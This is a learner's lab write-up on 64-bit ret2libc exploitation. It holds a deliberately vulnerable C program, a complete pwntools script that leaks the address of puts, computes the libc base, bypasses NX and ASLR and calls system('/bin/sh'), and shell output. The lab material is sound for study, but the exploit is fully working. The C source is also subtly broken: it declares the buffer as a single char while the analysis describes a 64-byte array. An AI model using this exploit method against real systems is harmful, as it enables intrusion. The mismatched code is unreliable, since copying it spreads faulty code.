### Phase 5: Binary Exploitation II – Defeating Mitigations (ret2libc)

This repository documents my work for Phase 5 of the Cyber Security Researcher track. It covers bypassing modern binary mitigations (NX, ASLR), Return-Oriented Programming (ROP), information leaking (libc base calculation), 16-byte stack alignment (movaps), and executing a 2-stage ret2libc exploit to gain an interactive shell.

--------------------------------------------------------------------------------

#### Lab Exercises: Bypassing Mitigations (ret2libc)

##### Exercise 1: 2-Stage ret2libc Exploit (vuln / exploit.py)

In this exercise, I analyzed a C program (`vuln.c`) containing a stack buffer overflow vulnerability where no built-in `win()` function existed, and binary protections included **NX** (Non-Executable Stack) and **ASLR** (Address Space Layout Randomization).

###### Vulnerability Analysis
The target function `vulnerable()` reads up to 256 bytes into a 64-byte local stack buffer using `read(0, buffer, 256)`:
```c
void vulnerable(void) {
    char buffer;
    puts("Enter data:");
    read(0, buffer, 256);
    puts("Done.");
}
```
Because input length exceeds destination capacity, writing past 64 bytes overflows into adjacent stack memory, corrupting Saved RBP (8 bytes) and overwriting the Return Address (RIP) at offset 72.

###### Offset & Memory Layout
* **Buffer Size:** 64 bytes
* **Saved RBP:** 8 bytes
* **Total Offset to Return Address (RIP):** 72 bytes
* **Mitigations Checked (`checksec`):**
  * **NX:** Enabled (Stack is non-executable; shellcode injection blocked)
  * **ASLR:** Enabled (System-wide randomization of `libc` base addresses)
  * **Canary:** Disabled (`-fno-stack-protector`)
  * **PIE:** Disabled (`-no-pie` at `0x400000`)

###### Exploit Workflow & ROP Chain Construction
Since NX prevents stack execution and ASLR randomizes `libc` addresses on each execution, a **two-stage ROP exploit** was constructed:

1. **Stage 1 – Memory Information Leak & Main Loop:**
   * **Target:** Expose the runtime memory location of `puts()` from the Global Offset Table (GOT).
   * **ROP Chain:** `pop_rdi` -> `elf.got["puts"]` -> `elf.plt["puts"]` -> `elf.symbols["main"]`.
   * **Execution:** Calls `puts(got["puts"])` to print the dynamic RAM address of `puts()`, then returns cleanly to `main()` to await Stage 2 input without crashing.

2. **`libc` Base & Symbol Resolution:**
   * Extracted the 6-byte leaked address using `ljust(8, b"\x00")` and unpacked it with `u64()`.
   * Calculated the static `libc` base: `libc.address = leaked_puts - libc.symbols["puts"]`.
   * Dynamically resolved `system()` and the `"/bin/sh"` string addresses:
     * `system_addr = libc.symbols["system"]`
     * `bin_sh_addr = next(libc.search(b"/bin/sh\x00"))`

3. **Stage 2 – Stack Alignment & Shell Execution:**
   * Prepended a single `ret` gadget to enforce 16-byte stack alignment required by 64-bit System V ABI / SSE instructions (`movaps`).
   * **ROP Chain:** `ret_gadget` -> `pop_rdi` -> `bin_sh_addr` -> `system_addr`.
   * **Execution:** Populated `RDI` with the address of `"/bin/sh"` and executed `system()`, spawning an interactive `/bin/sh` shell.

###### Source Code (`vuln.c`)
```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void __attribute__((naked)) gadget(void) {
    __asm__("pop %rdi; ret");
}

void vulnerable(void) {
    char buffer;
    puts("Enter data:");
    read(0, buffer, 256);
    puts("Done.");
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    vulnerable();
    return 0;
}
```

###### Exploit Script (`exploit.py`)
```python
from pwn import *

# 1. Load target binary and dynamic libc
elf = context.binary = ELF("./vuln")
libc = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6")

OFFSET = 72

# 2. Locate ROP gadgets
rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address

# 3. Stage 1: Leak puts() GOT address & return to main
payload1 = flat({
    OFFSET: [
        pop_rdi,
        elf.got["puts"],
        elf.plt["puts"],
        elf.symbols["main"],
    ]
})

io = process("./vuln")
io.recvuntil(b"Enter data:")
io.sendline(payload1)
io.recvuntil(b"Done.\n")

# 4. Extract leaked address and calculate libc base
leaked_puts = u64(io.recvline().strip().ljust(8, b"\x00"))
log.info(f"Leaked puts address: {hex(leaked_puts)}")

libc.address = leaked_puts - libc.symbols["puts"]
log.info(f"libc base address: {hex(libc.address)}")

# 5. Stage 2: Execute system("/bin/sh") with 16-byte stack alignment
system_addr = libc.symbols["system"]
bin_sh_addr = next(libc.search(b"/bin/sh\x00"))
ret_gadget = rop.find_gadget(["ret"]).address

payload2 = flat({
    OFFSET: [
        ret_gadget,    # Stack alignment (movaps fix)
        pop_rdi,
        bin_sh_addr,
        system_addr,
    ]
})

io.recvuntil(b"Enter data:")
io.sendline(payload2)
io.interactive()
```

###### Verification
Running `python3 exploit.py` successfully leaked the `libc` address, bypassed ASLR and NX, and spawned an interactive shell:
```text
[*] Leaked puts address: 0x7ffff7a0d310
[*] libc base address: 0x7ffff7800000
[*] Switching to interactive mode
$ whoami
liel_01
$ id
uid=1000(liel_01) gid=1000(liel_01)
```
* **Result:** Interactive `/bin/sh` shell obtained (`ret2libc_success`).

--------------------------------------------------------------------------------
